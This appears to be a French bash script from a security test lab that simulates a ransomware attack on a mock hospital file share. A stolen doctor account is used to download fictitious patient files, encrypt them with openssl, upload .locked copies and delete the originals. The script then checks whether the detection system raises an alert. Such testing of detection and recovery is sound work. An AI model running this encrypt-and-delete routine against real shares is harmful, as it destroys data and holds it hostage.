#!/usr/bin/env bash
# Scénario 2 : un compte de médecin volé remplace les dossiers fictifs par des versions chiffrées.
# N'agit que sur les fichiers dossier_*.txt du partage « patients » de la maquette.
. "$(dirname "$0")/commun.sh"; charger_secrets
S="$RESULTATS/attaque-rancongiciel-$(horodatage).txt"
D="$(mktemp -d)"; trap 'rm -rf "$D"' EXIT; mkdir "$D/clair" "$D/chiffre"

titre "Copie de sauvegarde et empreintes avant l'attaque"
sauv 'sudo systemctl start sts-replication.service; sudo journalctl -u sts-replication -n 20 -o cat | grep "^copie" | tail -1'
nas 'sudo bash -c "cd /coffre/hopital/patients && find . -type f -print0 | sort -z | xargs -0 sha256sum"' > "$RESULTATS/empreintes-avant.txt"
[ -s "$RESULTATS/empreintes-avant.txt" ] || erreur "aucun dossier : lancez d'abord ./03-donnees-et-trafic.sh"
sauv 'sudo zfs list -H -t snapshot -d 1 -o name -s creation sauvegarde/hopital | tail -1 | cut -d@ -f2' > "$RESULTATS/snapshot-sain.txt"
ok "$(wc -l < "$RESULTATS/empreintes-avant.txt") fichiers, copie saine : $(cat "$RESULTATS/snapshot-sain.txt")"
sleep 2
avant=$(sauv 'wc -l < /var/log/sts/alertes.log'); debut=$(date +%s)

titre "Attaque"
smb dr.ndiaye patients "lcd $D/clair; prompt OFF; mget dossier_*.txt" >/dev/null 2>&1
CLE=$(openssl rand -hex 16)
for f in "$D"/clair/*.txt; do
  openssl enc -aes-256-ctr -pbkdf2 -iter 1 -pass "pass:$CLE" -in "$f" -out "$D/chiffre/$(basename "$f").locked"
  echo "put $D/chiffre/$(basename "$f").locked $(basename "$f").locked"; echo "rm $(basename "$f")"
done > "$D/commandes"
smbclient "//$IP_NAS/patients" -m SMB3 --client-protection=encrypt -U "dr.ndiaye%${MDP_dr_ndiaye}" < "$D/commandes" >/dev/null 2>&1
nas 'sudo bash -c "ls /coffre/hopital/patients | head -5; echo ...; echo fichiers chiffres : \$(ls /coffre/hopital/patients | grep -c locked)"'
. "$RACINE/attendre-alerte.sh"; attendre_alerte "type rancongiciel" "$avant" "$debut" | tee "$S"
